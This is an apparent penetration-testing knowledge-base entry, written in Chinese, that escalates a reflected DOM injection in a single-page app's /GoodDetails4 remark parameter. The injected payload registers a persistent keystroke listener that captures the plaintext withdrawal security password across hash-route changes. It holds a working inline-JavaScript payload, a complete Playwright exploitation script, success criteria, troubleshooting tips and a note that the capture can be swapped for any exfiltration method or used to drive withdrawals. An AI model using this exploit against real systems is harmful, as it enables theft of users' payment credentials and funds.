# SPA /GoodDetails4 remark DOM 注入 → 跨 hash 路由持久 input 监听 → 实时截获提现「安全密码」明文

> 基础 sink（remark/promise → innerHTML）见知识库条目 **id=1030**。本条只记「升级利用面」，不重复静态逆向过程。

## 一句话
`/GoodDetails4?remark=` 的反射 DOM 注入不只是「能读 localStorage.token」：载荷在 `document` 上以 **capture 阶段**注册 `input` 监听器。SPA 的 hash 路由切换**不重载页面**，该监听器在注入所在的详情页组件卸载后依然存活，因此切到 `/WithDraw` 提现页后可以**逐键截获「请输入安全密码」弹窗的明文**，并镜像到 `document.title`。再切 `/BidNow` 仍持续捕获 —— 说明是持久驻留，不是单路由一次性。

## 前置条件
1. 基础 sink 在线：线上 chunk 命中 `D=["innerHTML"]`、`innerHTML:(0,i.SU)(u).remark`、`var e=(0,s.yj)(),u=e.query`（取法见 id=1030）。
2. 站点**无 CSP**：`curl -sD- -o /dev/null https://<TARGET>/index.html` 的响应头里没有 `Content-Security-Policy`（内联事件处理器可执行）。
3. 受害者已有登录态：**`localStorage.token` 存在即可**，前端路由守卫只判断存在性，任意非空值通过。
4. 反射型投递：受害者点击构造好的 hash 链接（无需落库、无需账号）。
5. 受害者在 SPA 内以 **hash 变更**导航（`location.hash=...`），不能整页 reload —— 整页重载会丢掉监听器。

## 载荷（按本次实测日志格式复原的等价版本）
```html
<svg onload="window.__zqLog='';window.__zqHooked=1;
document.addEventListener('input',function(e){
  var t=e.target||{};
  window.__zqLog+='|'+(t.className||'')+'/'+(t.type||'')+'='+(t.value||'');
  document.title='ZQPWD'+window.__zqLog;
},true);">
```
要点：
- `capture=true`（第三个参数）：先于组件自身的 input 处理拿到值，且对 `opacity:0` 的真实输入框同样生效。
- 只依赖 `document.addEventListener`，**不碰网络、不 eval**，不触发任何外连。
- 观测到的日志形如 `|q-field__native q-placeholder/text=1`、`|nut-input-real/number=135790`，与上面的拼接格式一致。

## 复现（Playwright，零出网）
```python
import json
from urllib.parse import quote
from playwright.sync_api import sync_playwright

HOST  = "<TARGET_HOST>"                     # 例：d3jcuqt3vpk96g.cloudfront.net
BASE  = f"https://{HOST}/index.html"
PAYLOAD = ('<svg onload="window.__zqLog=\'\';window.__zqHooked=1;'
           'document.addEventListener(\'input\',function(e){var t=e.target||{};'
           'window.__zqLog+=\'|\'+(t.className||\'\')+\'/\'+(t.type||\'\')+\'=\'+(t.value||\'\');'
           'document.title=\'ZQPWD\'+window.__zqLog;},true);">')
URL = (BASE + "#/GoodDetails4?three_day_freed=a,b&six_day_freed=c,d&thirty_day_freed=e,f"
       "&remark=" + quote(PAYLOAD, safe=""))

with sync_playwright() as p:
    b = p.chromium.launch(executable_path="/usr/bin/google-chrome", headless=True)
    ctx = b.new_context()
    # 只放行目标主机；其余（尤其后端 API 域）一律 204，保证零出网
    ctx.route("**/*", lambda r: r.continue_() if HOST in r.request.url else r.fulfill(status=204))
    page = ctx.new_page()

    page.goto(BASE)
    page.evaluate("localStorage.setItem('token','probe-token')")   # 守卫只查存在性
    page.goto(URL)
    print("PHASE1", page.evaluate("()=>({hooked:window.__zqHooked||0,log:window.__zqLog||'',title:document.title})"))

    # PHASE2 跨路由（不重载）
    page.evaluate("location.hash='#/WithDraw'")
    page.wait_for_selector("input.q-field__native", timeout=15000)
    print("PHASE2", page.inner_text("body")[:200])

    # PHASE3 金额输入被捕获
    page.fill("input.q-field__native", "1")
    print("PHASE3 log =", page.evaluate("window.__zqLog"))

    # PHASE4 打开安全密码弹窗并键入假串
    page.click(".reg-btn")
    page.wait_for_selector(".nut-shortpsd-title", timeout=15000)
    page.focus("input.nut-input-real")
    for d in "135790":
        page.keyboard.type(d, delay=150)
    print("PHASE4", page.evaluate("()=>({log:window.__zqLog,title:document.title})"))

    # PHASE5 再切一次路由，确认监听器仍存活
    page.evaluate("location.hash='#/BidNow?id=1&amount=1&selectDays=180&create_amount=1&day_report=1&equity=1&title=zqTitle&pic=data:,'")
    page.wait_for_selector("input.van-stepper__input", timeout=15000)
    page.fill("input.van-stepper__input", "2468")
    print("PHASE5", page.evaluate("window.__zqLog"))
    b.close()
```
（运行时按需把 `three_day_freed / six_day_freed / thirty_day_freed` 补齐；缺这些 setup 期强解引用的字面量参数会导致路由渲染中断、sink 不执行 —— 见 id=1030 的命中矩阵。）

## 判据
- **PHASE1**：`window.__zqHooked===1`，`__zqLog` 为空（注入成功但还没输入）。
- **PHASE2**：URL hash 变了但无整页加载，body 出现「提现 / 提现金额 / 请输入提现金额 / 立即发起」，`.reg-btn` 与 `input.q-field__native` 就位。
- **PHASE3**：`__zqLog` 追加 `|q-field__native q-placeholder/text=1`。
- **PHASE4**：`.nut-shortpsd-title` 文案为「请输入安全密码」，弹窗内 `input.nut-input-real` 为 `type=number, maxlength=6, opacity:0`；键入 `135790` 后 `__zqLog` 依次为 `...=1|...=13|...=135|...=1357|...=13579|...=135790`，`document.title` 同步为 `ZQPWD|...|nut-input-real/number=135790` —— **逐键明文**，判阳性。
- **PHASE5**：路由再变、组件再卸载，`van-stepper__input/tel=2468` 仍被追加 → 证明监听器是 document 级持久驻留。

## 影响与边界（照抄可用）
- 已实锤：反射 DOM 注入可执行任意内联 JS；注册在 `document` 上的 capture 监听器**跨 hash 路由存活**；能实时拿到提现流程「安全密码」明文（本次为假串）。
- 未验证（不要宣称）：后端鉴权、是否真能提交提现/动资金；后端 API 主机在授权范围外，本次零出网、未提交真实提现。
- 危害路径：受害者已登录 + 点一次构造链接 → 明文安全密码进攻击者可控位置（本例镜像到 title/变量，实际投递可换成任意外带方式或直接驱动提现）。

## 常见失败原因
1. **整页重载**：用 `page.goto('#/WithDraw')` 或直接打开新 URL → document 监听器丢失。必须 `location.hash=...` 在同一文档内切。
2. 漏了 setup 期字面量参数（`three_day_freed` 等）→ 详情页渲染抛错，sink 没执行，`__zqHooked` 一直不是 1。
3. 参数写在 `?` 而不是 `#` 之后，或 `<`/`"`/`#`/`&` 没有整体 URL-encode → 路由解析失败或载荷被截断。
4. 没设 `localStorage.token` → 守卫重定向到登录，注入页根本没渲染。
5. 等待时机不对：提现页/弹窗是异步渲染，必须 `wait_for_selector`（`.reg-btn`、`.nut-shortpsd-title`、`input.nut-input-real`），否则拿到空值误判失败。
6. SPA 路由会改写 `document.title` 覆盖观测值 → 判据优先看 `window.__zqLog`，title 只是同步镜像。
7. 目标加了 CSP → 内联 onload 被拦，先 `curl -D-` 看响应头，命中 CSP 就别在这条路耗。

## 与已有条目的关系
- **id=1030**（`自研-spa-3.7.6-gooddetails-2-3-4-5-6-hash-路由-query-参数-remark`）：同产品、同 sink、同入口，已验证 DOM 注入与可读 localStorage token/user。
- **本条**：同一根因的**升级利用面**（跨路由持久驻留 + 实时截获安全密码明文），载荷与验证方法与 1030 不同，故单列；打这类目标时两条配合使用：1030 定 sink，本条打影响。